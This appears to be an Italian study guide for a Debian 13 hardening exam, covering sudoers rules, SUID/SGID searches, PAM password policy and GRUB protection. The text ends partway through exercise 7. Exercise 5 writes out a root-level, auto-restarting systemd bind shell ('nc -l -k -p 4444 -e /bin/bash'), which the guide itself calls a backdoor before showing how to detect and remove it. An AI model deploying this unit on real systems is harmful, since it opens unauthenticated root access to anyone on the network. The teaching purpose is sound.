# Esercizi di Preparazione all'Esame di Hardening (Debian 13)

Raccolta completa e commentata dei **18 esercizi di preparazione** assegnati dal professore per la prova pratica di Hardening su **Debian 13**.

Ogni esercizio include sia il **procedimento manuale** (per capire e testare passo per passo) sia la **versione da script Bash (`esN.sh`)** pronta per la modalità d'esame (completamente automatizzata, non-interattiva, lanciabile dalla home `~` dell'utente con `sudo NOPASSWD`).

> **Regole di consegna all'esame (Descrizione Hardening)**:
> - Consegna: **uno script Bash (`.sh`) per ogni esercizio** che risolve l'esercizio in maniera **completamente automatizzata** (nessun comando interattivo!).
> - Gli script vengono lanciati dalla **cartella home (`~`)** dell'utente fornito (già presente in `sudoers` con `NOPASSWD`), quindi usa sempre `sudo` per i comandi amministrativi.
> - Testa sempre lo script finale su uno **snapshot pulito** della VM prima di consegnarlo.
> - **Prerequisito nei nostri esempi**: usiamo `mario` (o `studente`) come utente di test non privilegiato (`sudo useradd -m -s /bin/bash mario && echo "mario:Test!123" | sudo chpasswd`). All'esame sostituisci con il nome utente/percorso richiesto nella traccia. Verifica sempre i percorsi dei binari con `which <comando>` prima di inserirli in `sudoers`.

---

## Indice

1. [Esercizio 1 — Configurare `sudo` per un solo comando specifico (es. `nmap`)](#esercizio-1--configurare-sudo-per-un-solo-comando-specifico-es-nmap)
2. [Esercizio 2 — Configurare `sudo` per un comando filtrando i parametri (3 varianti)](#esercizio-2--configurare-sudo-per-un-comando-filtrando-i-parametri-3-varianti)
3. [Esercizio 3 — Cercare tutti gli eseguibili con bit SUID](#esercizio-3--cercare-tutti-gli-eseguibili-con-bit-suid)
4. [Esercizio 4 — Cercare tutti gli eseguibili con bit SGID](#esercizio-4--cercare-tutti-gli-eseguibili-con-bit-sgid)
5. [Esercizio 5 — Unit file di Systemd per una Bind Shell (netcat + bash)](#esercizio-5--unit-file-di-systemd-per-una-bind-shell-netcat--bash)
6. [Esercizio 6 — Installare e configurare PAM per requisiti minimi della password](#esercizio-6--installare-e-configurare-pam-per-requisiti-minimi-della-password)
7. [Esercizio 7 — Impostare una password su GRUB contro parametri kernel non standard](#esercizio-7--impostare-una-password-su-grub-contro-parametri-kernel-non-standard)
8. [Esercizio 8 — Rendere `/var/log` leggibile solo da `root`](#esercizio-8--rendere-varlog-leggibile-solo-da-root)
9. [Esercizio 9 — Configurare un utente per fare `cat` dei log senza essere amministratore](#esercizio-9--configurare-un-utente-per-fare-cat-dei-log-senza-essere-amministratore)
10. [Esercizio 10 — Trovare tutti i processi con un file descriptor aperto in `/var/log`](#esercizio-10--trovare-tutti-i-processi-con-un-file-descriptor-aperto-in-varlog)
11. [Esercizio 11 — Docker e rischio di Privilege Escalation (analisi e hardening)](#esercizio-11--docker-e-rischio-di-privilege-escalation-analisi-e-hardening)
12. [Esercizio 12 — Cercare file scrivibili da tutti nella home di un utente](#esercizio-12--cercare-file-scrivibili-da-tutti-nella-home-di-un-utente)
13. [Esercizio 13 — Cercare directory scrivibili da tutti nella home di un utente](#esercizio-13--cercare-directory-scrivibili-da-tutti-nella-home-di-un-utente)
14. [Esercizio 14 — Creare un utente con la password che scade ogni giorno](#esercizio-14--creare-un-utente-con-la-password-che-scade-ogni-giorno)
15. [Esercizio 15 — `iptables`: accesso alla macchina SOLO via SSH (TCP 22)](#esercizio-15--iptables-accesso-alla-macchina-solo-via-ssh-tcp-22)
16. [Esercizio 16 — `iptables`: SSH solo da `1.2.3.4` e Webserver (80, 443) da qualunque IP](#esercizio-16--iptables-ssh-solo-da-1234-e-webserver-80-443-da-qualunque-ip)
17. [Esercizio 17 — `iptables`: bloccare tutto il traffico Internet in uscita, ma far funzionare il Webserver (80, 443)](#esercizio-17--iptables-bloccare-tutto-il-traffico-internet-in-uscita-ma-far-funzionare-il-webserver-80-443)
18. [Esercizio 18 — `iptables`: accesso alla macchina SOLO via SSH (22) e Webserver (80, 443)](#esercizio-18--iptables-accesso-alla-macchina-solo-via-ssh-22-e-webserver-80-443)
    - [Persistenza automatica da script per gli esercizi 15–18](#persistenza-automatica-da-script-per-gli-esercizi-1518)

---

## Esercizio 1 — Configurare `sudo` per un solo comando specifico (es. `nmap`)

> **Consegna del prof**: *Configura sudo affinchè un utente possa eseguire solo un comando specifico (e.s: nmap)*

**Obiettivo**: permettere a un utente (es. `mario`) di eseguire solo `nmap` come `root` e nient'altro.

### Procedimento manuale
1. Verifica il percorso assoluto di `nmap`:

   ```bash
   which nmap
   # Output tipico su Debian 13: /usr/bin/nmap
   ```

2. Crea un file dedicato in `/etc/sudoers.d/` usando `visudo` (mai modificare a mano senza `visudo`):

   ```bash
   sudo visudo -f /etc/sudoers.d/mario-nmap
   ```

   Inserisci:

   ```sudoers
   mario ALL=(root) /usr/bin/nmap
   ```

   *(Se non vuoi chiedere la password dell'utente aggiungi `NOPASSWD:` prima di `/usr/bin/nmap`.)*
3. Assicurati dei permessi del file (`visudo` di norma li imposta già):

   ```bash
   sudo chmod 440 /etc/sudoers.d/mario-nmap
   sudo visudo -c
   ```

### Versione da script Bash (`es1.sh`)

#### Variante — Versione corta (hardcodata — consigliata all'esame)

```bash
#!/bin/bash
echo "mario ALL=(root) /usr/bin/nmap" | sudo tee /etc/sudoers.d/mario-nmap
sudo chmod 440 /etc/sudoers.d/mario-nmap
sudo visudo -cf /etc/sudoers.d/mario-nmap
```

#### Variante — Versione con variabili (più riutilizzabile)

```bash
#!/bin/bash
UTENTE="mario"
NMAP_PATH=$(which nmap)

echo "$UTENTE ALL=(root) $NMAP_PATH" | sudo tee /etc/sudoers.d/$UTENTE-nmap
sudo chmod 440 /etc/sudoers.d/$UTENTE-nmap
sudo visudo -cf /etc/sudoers.d/$UTENTE-nmap
```

#### Variante — Con `NOPASSWD:` su un singolo comando (senza chiedere la password)

```bash
#!/bin/bash
echo "mario ALL=(root) NOPASSWD: /usr/bin/nmap" | sudo tee /etc/sudoers.d/mario-nmap
sudo chmod 440 /etc/sudoers.d/mario-nmap
sudo visudo -cf /etc/sudoers.d/mario-nmap
```

#### Variante — Con `NOPASSWD:` su TUTTI i comandi (configurazione dell'utente d'esame)

```bash
#!/bin/bash
echo "studente ALL=(ALL:ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/studente-nopasswd
sudo chmod 440 /etc/sudoers.d/studente-nopasswd
sudo visudo -cf /etc/sudoers.d/studente-nopasswd
```

### Verifica

```bash
sudo -l -U mario
su - mario
sudo nmap -sn 127.0.0.1     # DEVE funzionare
sudo ls /root               # DEVE essere negato
```

---

## Esercizio 2 — Configurare `sudo` per un comando filtrando i parametri (3 varianti)

> **Consegna del prof**: *Configura sudo affinchè un utente possa eseguire solo un comando specifico ma senza un parametro (e.s: si puo eseguire nmap ma non nmap -p)*  
> *Nota: si possono mettere espressioni regolari nel file sudoers*

Su Debian 12/13 `sudo` (≥ 1.9.10) supporta le **espressioni regolari POSIX ERE** negli argomenti, racchiuse tra `^` e `$`.  
Ricorda due regole chiave di `sudoers`:
- **Le voci separate da virgola si leggono da sinistra a destra e vince sempre l'ULTIMA che fa match**: la prima (senza `!`) **permette** il comando, le successive con `!` aggiungono **negazioni/eccezioni** (se inverti l'ordine, la regola permissiva finale annulla la negazione!).
- Negli script usa gli **apici singoli `'...'`** dentro `echo`, così Bash non interpreta `$` o `!` nella regex.

### Variante A — Senza UNO specifico parametro (es. sì `nmap`, ma NON `nmap -p`)
- Regola manuale (`sudo visudo -f /etc/sudoers.d/mario-nmap`):

  ```sudoers
  mario ALL=(root) /usr/bin/nmap, !/usr/bin/nmap ^.*-p.*$
  ```

  *(Se vuoi evitare di bloccare anche un hostname che contiene `-p` nel nome tipo `my-pc.local`, usa `^(.* )?-p.*$`.)*

- **Script Bash (`es2_senza_parametro.sh`)**:

  ```bash
  #!/bin/bash
  echo 'mario ALL=(root) /usr/bin/nmap, !/usr/bin/nmap ^.*-p.*$' | sudo tee /etc/sudoers.d/mario-nmap
  sudo chmod 440 /etc/sudoers.d/mario-nmap
  sudo visudo -cf /etc/sudoers.d/mario-nmap
  ```

- **Verifica**: `sudo nmap 127.0.0.1` e `sudo nmap -sV 127.0.0.1` → **OK**; `sudo nmap -p 80 127.0.0.1` e `sudo nmap 127.0.0.1 -p 80` → **NEGATO**.

- **E se devi vietare PIÙ parametri** (es. sia `-p` sia `-z`, oppure `-sS`): hai due modi equivalenti:
  1. **Con una sola regex usando `|` (OR)** *(funziona anche con flag lunghi come `--script`)*:

     ```sudoers
     mario ALL=(root) /usr/bin/nmap, !/usr/bin/nmap ^.*(-p|-z).*$
     ```

  2. **Aggiungendo un'altra negazione separata da virgola**:

     ```sudoers
     mario ALL=(root) /usr/bin/nmap, !/usr/bin/nmap ^.*-p.*$, !/usr/bin/nmap ^.*-z.*$
     ```

  Nello script Bash basta sostituire la riga dentro `echo '...'`:

  ```bash
  #!/bin/bash
  echo 'mario ALL=(root) /usr/bin/nmap, !/usr/bin/nmap ^.*(-p|-z).*$' | sudo tee /etc/sudoers.d/mario-nmap
  sudo chmod 440 /etc/sudoers.d/mario-nmap
  sudo visudo -cf /etc/sudoers.d/mario-nmap
  ```

### Variante B — Senza NESSUN parametro
Ci sono due casi possibili:

1. **Nessun argomento in assoluto** (solo il comando nudo `sudo nmap`, usando `""` in `sudoers`):

   ```bash
   #!/bin/bash
   echo 'mario ALL=(root) /usr/bin/nmap ""' | sudo tee /etc/sudoers.d/mario-nmap
   sudo chmod 440 /etc/sudoers.d/mario-nmap
   sudo visudo -cf /etc/sudoers.d/mario-nmap
   ```

   - **Verifica**: `sudo nmap` → **OK**; `sudo nmap 127.0.0.1` e `sudo nmap -p 80 127.0.0.1` → **NEGATO**.

2. **Sì target IP/host, ma NESSUN flag con `-`** (es. `sudo nmap 127.0.0.1` OK, ma qualsiasi `-p`, `-sV`, `-sS` negato):

   ```bash
   #!/bin/bash
   echo 'mario ALL=(root) /usr/bin/nmap, !/usr/bin/nmap ^.*-.*$' | sudo tee /etc/sudoers.d/mario-nmap
   sudo chmod 440 /etc/sudoers.d/mario-nmap
   sudo visudo -cf /etc/sudoers.d/mario-nmap
   ```

   - **Verifica**: `sudo nmap 127.0.0.1` → **OK**; `sudo nmap -sV 127.0.0.1` e `sudo nmap -p 80 127.0.0.1` → **NEGATO**.

### Variante C — SOLO con uno specifico parametro
1. **Parametro specifico + target libero** (es. può eseguire SOLO `sudo nmap -sV <target>`):

   ```bash
   #!/bin/bash
   echo 'mario ALL=(root) /usr/bin/nmap ^-sV [0-9a-zA-Z.:/-]+$' | sudo tee /etc/sudoers.d/mario-nmap
   sudo chmod 440 /etc/sudoers.d/mario-nmap
   sudo visudo -cf /etc/sudoers.d/mario-nmap
   ```

   - **Verifica**: `sudo nmap -sV 127.0.0.1` → **OK**; `sudo nmap 127.0.0.1` e `sudo nmap -p 80 127.0.0.1` → **NEGATO**.

2. **Comando + argomenti completamente fissi** (es. può eseguire SOLO quell'esatto comando `sudo nmap -sn 127.0.0.1`):

   ```bash
   #!/bin/bash
   echo 'mario ALL=(root) /usr/bin/nmap -sn 127.0.0.1' | sudo tee /etc/sudoers.d/mario-nmap
   sudo chmod 440 /etc/sudoers.d/mario-nmap
   sudo visudo -cf /etc/sudoers.d/mario-nmap
   ```

   - **Verifica**: `sudo nmap -sn 127.0.0.1` → **OK**; qualsiasi altro argomento → **NEGATO**.

3. **E se sono permessi PIÙ parametri** (es. `-sV` oppure `-sn`):
   - **Uno O l'altro parametro (OR)** — con una sola regex usando `|` oppure con due regole separate da virgola:

     ```sudoers
     # Modo 1: con | (OR) in un'unica regex
     mario ALL=(root) /usr/bin/nmap ^(-sV|-sn) [0-9a-zA-Z.:/-]+$

     # Modo 2: due regole permesse separate da virgola
     mario ALL=(root) /usr/bin/nmap ^-sV [0-9a-zA-Z.:/-]+$, /usr/bin/nmap ^-sn [0-9a-zA-Z.:/-]+$
     ```

   - **Entrambi i parametri insieme (AND)** (es. `sudo nmap -sV -Pn <target>`):

     ```sudoers
     mario ALL=(root) /usr/bin/nmap ^-sV -Pn [0-9a-zA-Z.:/-]+$
     ```

   - **Script Bash** (esempio OR con `-sV` o `-sn`):

     ```bash
     #!/bin/bash
     echo 'mario ALL=(root) /usr/bin/nmap ^(-sV|-sn) [0-9a-zA-Z.:/-]+$' | sudo tee /etc/sudoers.d/mario-nmap
     sudo chmod 440 /etc/sudoers.d/mario-nmap
     sudo visudo -cf /etc/sudoers.d/mario-nmap
     ```

---

## Esercizio 3 — Cercare tutti gli eseguibili con bit SUID

> **Consegna del prof**: *Cercare tutti gli eseguibili con SUID*

**Obiettivo**: individuare sul sistema tutti i file regolari con il bit **SUID** (`4000`) attivo.

### Procedimento manuale

```bash
find / -type f -perm -4000 2>/dev/null
```

Variante più dettagliata (mostra permessi, proprietario, gruppo, dimensione):

```bash
find / -type f -perm -4000 -ls 2>/dev/null
# oppure solo quelli di proprietà di root e anche eseguibili:
find / -type f -user root -perm -4000 -executable 2>/dev/null
```

**Cosa ricordare**:
- `-perm -4000` (con il `-` davanti!) significa "almeno il bit SUID impostato". Senza `-` cercherebbe permessi esattamente `4000` (`---S------`).
- `2>/dev/null` nasconde i messaggi `Permission denied` quando si esegue da utente non root.
- In fase di hardening/VA, controlla sempre se ci sono binari anomali (es. `find`, `vim`, `python3`, `bash`, `cp`) con SUID `root`: sono vettori classici di privilege escalation.

### Versione da script Bash (`es3.sh`)

```bash
#!/bin/bash
sudo find / -type f -perm -4000 2>/dev/null
```

#### Variante — Notazione simbolica leggibile (`-u=s`)

```bash
#!/bin/bash
sudo find / -type f -perm -u=s 2>/dev/null
```

#### Variante — Rimuovere un bit SUID sospetto o TUTTI i SUID (`es3_rimuovi_suid.sh`)
Se trovi un singolo eseguibile anomalo con SUID che non dovrebbe averlo:

```bash
sudo chmod u-s /percorso/del/file
```

Versione da script Bash per rimuovere tutti i SUID *(in `find`, `{}` viene sostituito dai file trovati e `+` li passa in blocco a `chmod`)*:

- **Versione sicura** (mantiene il SUID su `sudo`, altrimenti `sudo` smette di funzionare!):

  ```bash
  #!/bin/bash
  sudo find / -type f -perm -4000 ! -path "/usr/bin/sudo" -exec chmod u-s {} + 2>/dev/null
  # Equivalente simbolico:
  # sudo find / -type f -perm -u=s ! -path "/usr/bin/sudo" -exec chmod u-s {} + 2>/dev/null
  ```

- **Versione che toglie TUTTI i SUID senza eccezioni** *(ATTENZIONE: rompe `sudo`/`su`/`passwd`!)*:

  ```bash
  #!/bin/bash
  sudo find / -type f -perm -4000 -exec chmod u-s {} + 2>/dev/null
  # Equivalente simbolico:
  # sudo find / -type f -perm -u=s -exec chmod u-s {} + 2>/dev/null
  ```

> **Attenzione critica**: `/usr/bin/sudo` ha bisogno del bit SUID `root` per funzionare! Se lo togli, qualsiasi comando `sudo` successivo darà errore (`sudo: /usr/bin/sudo must be owned by uid 0 and have the setuid bit set`). Se devi escludere anche `su` e `passwd`, aggiungi `! -path "/usr/bin/su" ! -path "/usr/bin/passwd"`.

---

## Esercizio 4 — Cercare tutti gli eseguibili con bit SGID

> **Consegna del prof**: *Cercare tutti gli eseguibili con SGID*

**Obiettivo**: individuare sul sistema tutti i file regolari con il bit **SGID** (`2000`) attivo.

### Procedimento manuale

```bash
find / -type f -perm -2000 2>/dev/null
```

Con dettagli completi:

```bash
find / -type f -perm -2000 -ls 2>/dev/null
```

Per cercare **SUID oppure SGID (OR)** in un solo comando (due modi equivalenti):

```bash
# Modo 1: con -o (OR esplicito)
find / -type f \( -perm -4000 -o -perm -2000 \) -ls 2>/dev/null

# Modo 2: forma compatta con /6000 (4000 + 2000 = 6000; lo slash "/" significa "almeno uno dei bit")
find / -type f -perm /6000 -ls 2>/dev/null
```

Per cercare file che abbiano **sia SUID sia SGID contemporaneamente (AND)**:

```bash
# Modo 1: con -a (AND esplicito, o implicito omettendo -a)
find / -type f -perm -4000 -a -perm -2000 -ls 2>/dev/null

# Modo 2: forma compatta con -6000 (il trattino "-" significa "tutti i bit indicati")
find / -type f -perm -6000 -ls 2>/dev/null
```

### Versione da script Bash (`es4.sh`)

```bash
#!/bin/bash
sudo find / -type f -perm -2000 2>/dev/null
```

#### Variante — Notazione simbolica leggibile (`-g=s`)

```bash
#!/bin/bash
sudo find / -type f -perm -g=s 2>/dev/null
```

#### Variante — SUID + SGID insieme (`es4_suid_sgid.sh`)

```bash
#!/bin/bash
# SUID oppure SGID (OR)
sudo find / -type f -perm /6000 2>/dev/null
# Equivalente simbolico:
# sudo find / -type f -perm /u=s,g=s 2>/dev/null
```

```bash
#!/bin/bash
# Sia SUID sia SGID contemporaneamente (AND)
sudo find / -type f -perm -6000 2>/dev/null
# Equivalente simbolico:
# sudo find / -type f -perm -u=s,g=s 2>/dev/null
```

> **Attenzione alla differenza tra `/6000` e `-6000`!**
> - **`-perm /6000`** (oppure **`-perm /u=s,g=s`**): **OR** → trova tutti i file che hanno SUID **oppure** SGID (almeno uno dei due).
> - **`-perm -6000`** (oppure **`-perm -u=s,g=s`**): **AND** → trova *solo* i file che hanno **sia** SUID **sia** SGID attivi contemporaneamente!

#### Variante — Rimuovere un bit SGID sospetto o TUTTI gli SGID (`es4_rimuovi_sgid.sh`)
Singolo file:

```bash
sudo chmod g-s /percorso/del/file
```

Versione da script Bash per rimuovere tutti gli SGID:

```bash
#!/bin/bash
sudo find / -type f -perm -2000 -exec chmod g-s {} + 2>/dev/null
# Equivalente simbolico:
# sudo find / -type f -perm -g=s -exec chmod g-s {} + 2>/dev/null
```

---

## Esercizio 5 — Unit file di Systemd per una Bind Shell (netcat + bash)

> **Consegna del prof**: *Creare uno unit file di Systemd per permettere una shell aperta a tutti sulla rete (netcat in modalità listen con il processo /bin/bash) e provare a connettersi dalla propria macchina usando netcat*

**Obiettivo**: Creare un servizio systemd persistente che avvii una bind shell di rete (netcat in modalità listen con `/bin/bash`), abilitarla al boot e testare la connessione da remoto.

### Procedimento manuale

Gli unit file personalizzati vanno **sempre** creati in `/etc/systemd/system/` (mai modificare quelli di sistema in `/lib/systemd/system/`).

1. Creiamo il file del servizio:
   ```bash
   sudo nano /etc/systemd/system/bind-shell.service
   ```

2. Inseriamo il seguente contenuto:
   ```ini
   [Unit]
   Description=Backdoor Shell di Rete per Esame Hardening
   After=network.target

   [Service]
   Type=simple
   # Utilizziamo netcat con l'opzione -e per eseguire /bin/bash e -k per mantenere la porta in ascolto
   # La sintassi può variare leggermente a seconda se si usa netcat-openbsd o netcat-traditional.
   # Su Debian 13 solitamente si usa:
   ExecStart=/bin/nc -l -k -p 4444 -e /bin/bash
   Restart=always
   RestartSec=5

   [Install]
   WantedBy=multi-user.target
   ```

3. Ricarichiamo systemd per far leggere il nuovo file, abilitiamo il servizio all'avvio e lo avviamo:
   ```bash
   sudo systemctl daemon-reload
   sudo systemctl enable --now bind-shell.service
   ```

4. Verifichiamo lo stato del servizio e la porta in ascolto:
   ```bash
   systemctl status bind-shell.service
   sudo ss -tulnp | grep 4444
   ```
   *(Spiegazione di `sudo ss -tulnp | grep 4444`: `ss` = Socket Statistics, il sostituto moderno di `netstat`, elenca le porte di rete aperte; `-t` TCP, `-u` UDP, `-l` solo porte in ascolto/listening, `-n` porte e IP numerici senza risoluzione DNS, `-p` mostra nome e PID del processo — serve `sudo` per vedere i processi di `root`; `| grep 4444` filtra solo la porta `4444`.)*

### Verifica — Come testare la Bind Shell

Dalla macchina host (o un'altra macchina nella stessa rete), usiamo netcat per connetterci:

```bash
nc <IP_DELLA_VM> 4444
```

> **Nota VirtualBox con rete NAT**: se la VM usa una scheda **NAT** (senza IP diretto Host-Only/Bridged), dall'host non puoi raggiungere la porta finché non aggiungi una regola di **Port Forwarding** in VirtualBox (**Dispositivi → Rete → Impostazioni di rete → Adapter 1 (Expert) → Port Forwarding → `+`**):
> - `Protocol: TCP` | `Host IP: 127.0.0.1` *(importante: mantieni sempre `127.0.0.1` per non esporre la porta sulla rete esterna!)* | `Host Port: 4444` | `Guest IP:` *(vuoto)* | `Guest Port: 4444`
> - Poi dall'host ti colleghi su `127.0.0.1 4444` (e a fine test ricordati di rimuovere sia la regola di Port Forwarding sia il servizio nella VM).

Una volta connessi, il terminale non mostrerà alcun prompt, ma saremo direttamente connessi alla shell della VM. Eseguiamo un comando per verificare:

```bash
id
whoami
```

### Versione da script Bash (`es5.sh`)

Questo script automatizza la creazione, l'avvio e il test locale della bind shell.

```bash

#!/bin/bash
set -euo pipefail

# Creazione dello unit file
cat << 'EOF' | sudo tee /etc/systemd/system/bind-shell.service > /dev/null
[Unit]
Description=Backdoor Shell di Rete per Esame Hardening
After=network.target

[Service]
Type=simple
# Nota: Assicurati che il pacchetto netcat sia installato (apt install netcat)
ExecStart=/bin/nc -l -k -p 4444 -e /bin/bash
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF

# Applica le modifiche a systemd
sudo systemctl daemon-reload

# Abilita e avvia il servizio
sudo systemctl enable --now bind-shell.service

# Test automatico locale (si connette e invia il comando 'id')
echo "=== Test connessione locale ==="
echo "id" | nc 127.0.0.1 4444 || echo "Connessione fallita (netcat installato?)"
```

#### Variante — Servizio di rete "innocuo" (solo per test)

Se netcat non è disponibile o la sintassi dell'ambiente di esame è differente, si può usare un server HTTP di Python come servizio di rete dimostrativo:

```ini
[Service]
Type=simple
User=nobody
Group=nogroup
ExecStart=/usr/bin/python3 -m http.server 9090 --bind 127.0.0.1
Restart=always
```

*(Nota: questa variante è limitata al localhost (`127.0.0.1`) e non è accessibile dalla rete esterna, quindi non utile per testare la connettività da fuori).*

**Alternativa nello script Bash usando `echo` su più righe** (al posto di `cat << 'EOF'`, evitando l'heredoc purché il testo interno non contenga apici singoli `'`):

```bash
#!/bin/bash
echo '[Unit]
Description=Servizio di rete dimostrativo
After=network.target

[Service]
Type=simple
User=nobody
Group=nogroup
ExecStart=/usr/bin/python3 -m http.server 9090 --bind 127.0.0.1
Restart=always

[Install]
WantedBy=multi-user.target' | sudo tee /etc/systemd/system/demo.service

sudo systemctl daemon-reload
sudo systemctl enable --now demo.service
```

### Analisi Hardening — Rilevare e bonificare servizi di rete sospetti

**Rischio di sicurezza**:  
Una bind shell (come quella appena creata) espone una shell interattiva su una porta di rete senza autenticazione né cifratura. Chiunque abbia accesso alla rete può eseguire comandi arbitrari con i privilegi dell'utente che esegue il processo (in questo caso `root`, poiché non abbiamo specificato `User=` nello unit file!). Questo la rende una backdoor persistente che sopravvive ai riavvii.

Come rilevare servizi sospetti in un audit:

```bash
sudo ss -tulnp                                    # Cerca porte aperte inattese e i relativi PID
systemctl list-unit-files --type=service          # Elenca i servizi abilitati al boot
ls -la /etc/systemd/system/                       # Controlla unit file custom non autorizzati
systemctl cat <nome-servizio>.service             # Ispeziona il contenuto dello unit file
```

Come bonificare e rimuovere uno unit file non autorizzato:

```bash
sudo systemctl disable --now bind-shell.service
sudo rm -f /etc/systemd/system/bind-shell.service
sudo systemctl daemon-reload
```

---

## Esercizio 6 — Installare e configurare PAM per requisiti minimi della password

> **Consegna del prof**: *Installare e configurare un modulo PAM per richiedere caratteristiche minime alla password (min 8 caratteri, maiuscole, minuscole e simboli)*

**Obiettivo**: imporre password con **minimo 8 caratteri**, almeno una **maiuscola**, una **minuscola** e un **simbolo**.

### Procedimento manuale
1. Installa il modulo `pam_pwquality` su Debian 13:

   ```bash
   sudo apt update
   sudo apt install -y libpam-pwquality
   ```

   L'installazione aggiorna automaticamente `/etc/pam.d/common-password` inserendo la riga con `pam_pwquality.so`:

   ```bash
   grep pwquality /etc/pam.d/common-password
   # Atteso: password requisite pam_pwquality.so retry=3
   ```

2. Configura i requisiti in `/etc/security/pwquality.conf`:

   ```bash
   sudo nano /etc/security/pwquality.conf
   ```

   Imposta (decommentando o aggiungendo in fondo):

   ```ini
   minlen = 8
   ucredit = -1
   lcredit = -1
   ocredit = -1
   enforce_for_root
   ```

   - `minlen = 8`: lunghezza minima 8 caratteri.
   - `ucredit = -1`: almeno 1 maiuscola (*segno negativo obbligatorio!*).
   - `lcredit = -1`: almeno 1 minuscola.
   - `ocredit = -1`: almeno 1 simbolo/carattere speciale ("other").
   - `enforce_for_root`: fa rispettare la policy anche quando è `root` a cambiare la password di un utente (utilissimo per i test!).

### Versione da script Bash (`es6.sh`)

```bash
#!/bin/bash
set -euo pipefail

sudo DEBIAN_FRONTEND=noninteractive apt-get update
sudo DEBIAN_FRONTEND=noninteractive apt-get install -y libpam-pwquality

cat << 'EOF' | sudo tee /etc/security/pwquality.conf > /dev/null
minlen = 8
ucredit = -1
lcredit = -1
ocredit = -1
enforce_for_root
EOF
```

#### Variante — Versione compatta con tutte le opzioni `pwquality.conf` commentate

> **Nota**: `sed 's/[[:space:]]*#.*$//; /^$/d'` rimuove automaticamente sia le righe commentate sia i `# descrizione` a fine riga prima di scrivere `/etc/security/pwquality.conf`. Così all'esame puoi lasciare tutte le descrizioni e ti basta aggiungere o togliere il `#` all'inizio della riga che ti serve!

```bash
#!/bin/bash
set -euo pipefail

sudo DEBIAN_FRONTEND=noninteractive apt-get update
sudo DEBIAN_FRONTEND=noninteractive apt-get install -y libpam-pwquality

sed 's/[[:space:]]*#.*$//; /^$/d' << 'EOF' | sudo tee /etc/security/pwquality.conf > /dev/null
minlen = 8                 # lunghezza minima della password (minimo tecnico: 6)
ucredit = -1               # almeno N maiuscole (valore negativo = minimo obbligatorio)
lcredit = -1               # almeno N minuscole
ocredit = -1               # almeno N simboli / caratteri speciali ("other")
enforce_for_root           # applica la policy anche quando è root a cambiare la password
# dcredit = -1             # almeno N cifre (valore negativo = minimo obbligatorio)
# minclass = 3             # almeno N classi diverse tra maiuscole, minuscole, cifre, simboli (1..4)
# maxrepeat = 3            # max caratteri uguali consecutivi (es. "aaa"; 0 = disabilitato)
# maxclassrepeat = 4       # max caratteri consecutivi della stessa classe (es. "1234"; 0 = disabilitato)
# maxsequence = 3          # max lunghezza sequenze monotone (es. "abc", "123"; 0 = disabilitato)
# difok = 5                # minimo caratteri diversi dalla vecchia password
# usercheck = 1            # vieta lo username nella password (1 = attivo [default], 0 = disabilitato)
# usersubstr = 3           # vieta sottostringhe dello username lunghe almeno N (0 = disabilitato)
# gecoscheck = 1           # vieta parole dal campo GECOS/nome completo in /etc/passwd
# dictcheck = 1            # controllo dizionario cracklib (1 = attivo [default], 0 = disabilitato)
# dictpath = /path/dict    # percorso personalizzato del dizionario cracklib
# badwords = parola1 admin # lista di parole vietate separate da spazi
# retry = 3                # numero di tentativi concessi prima dell'errore
# enforcing = 1            # 1 = blocca [default], 0 = avvisa soltanto senza bloccare
# local_users_only         # applica i controlli solo agli utenti locali in /etc/passwd
EOF

# Extra (fuori da pwquality): impedisce il riutilizzo delle ultime 5 password su pam_unix.so
# sudo sed -i '/^password.*pam_unix\.so/ { /remember=/! s/$/ remember=5/ }' /etc/pam.d/common-password
```

### Verifica

```bash
su - mario
passwd
# Prova "ciao1234"    -> RIFIUTATA (mancano maiuscola e simbolo)
# Prova "Ciao1234"    -> RIFIUTATA (manca simbolo)
# Prova "Ci@o12"      -> RIFIUTATA (meno di 8 caratteri)
# Prova "Cia0!Test"   -> ACCETTATA
```

---

## Esercizio 7 — Impostare una password su GRUB contro parametri kernel non standard

> **Consegna del prof**: *Imposta una password a GRUB così da non permettere l'avvio del sistema operativo con parametri del kernel non standard*

**Obiettivo**: impedire che all'avvio si possano modificare i parametri del kernel (tasto `e`) o aprire la console di GRUB (tasto `c`) senza autenticazione.

### Procedimento manuale
1. Genera l'hash PBKDF2 della password:

   ```bash
   grub-mkpasswd-pbkdf2
   ```

   Inserisci la password scelta e copia l'intera stringa `grub.pbkdf2.sha512.10000....`.

2. Aggiungi il superuser e l'hash a `/etc/grub.d/40_custom`:

   ```bash
   sudo nano /etc/grub.d/40_custom
   ```

   Aggiungi in fondo:

   ```text
   set superusers="admin"
   password_pbkdf2 admin grub.pbkdf2.sha512.10000.<INCOLLA_QUI_HASH_COMPLETO>
   ```

   Proteggi il file in lettura:

   ```bash
   sudo chmod u=rwx,go= /etc/grub.d/40_custom
   ```

3. Permetti l'avvio **normale** (parametri standard) senza password, bloccando solo la modifica dei parametri (`e`) e la shell GRUB (`c`):

   ```bash
   sudo nano /etc/grub.d/10_linux
   ```

   Trova la riga `CLASS=...` e aggiungi `--unrestricted`:

   ```bash
   CLASS="--class gnu-linux --class gnu --class os --unrestricted"
   ```

   *(Se invece vuoi chiedere la password anche per il boot normale, salta il punto 3.)*

4. Rigenera `/boot/grub/grub.cfg` e proteggilo:

   ```bash
   sudo update-grub
   sudo chmod u=rw,go= /boot/grub/grub.cfg
   ```

### Versione da script Bash (`es7.sh`)

```bash
#!/bin/bash
set -euo pipefail

GRUB_USER="admin"
GRUB_PASS="grub1234"   # semplice e senza simboli speciali (al boot GRUB usa layout tastiera US!)

# Genera l'hash PBKDF2 in modo non-interattivo
GRUB_HASH=$(printf '%s\n%s\n' "$GRUB_PASS" "$GRUB_PASS" | grub-mkpasswd-pbkdf2 | awk '/grub\.pbkdf2/{print $NF}')

# Scrive /etc/grub.d/40_custom pulito (evita duplicati se rilanciato)
cat << EOF | sudo tee /etc/grub.d/40_custom > /dev/null
#!/bin/sh
exec tail -n +3 \$0
set superusers="$GRUB_USER"
password_pbkdf2 $GRUB_USER $GRUB_HASH
EOF
sudo chmod u=rwx,go= /etc/grub.d/40_custom

# Permette l'avvio standard senza password, richiedendola solo per modificare i parametri (e) o shell GRUB (c)
if ! grep -q -- '--unrestricted' /etc/grub.d/10_linux; then
    sudo sed -i 's/^CLASS="\(.*\)"/CLASS="\1 --unrestricted"/' /etc/grub.d/10_linux
fi

# (Opzionale) Disabilita anche la voce "Recovery mode" dal menu di GRUB:
# echo 'GRUB_DISABLE_RECOVERY="true"' | sudo tee -a /etc/default/grub > /dev/null

sudo update-grub
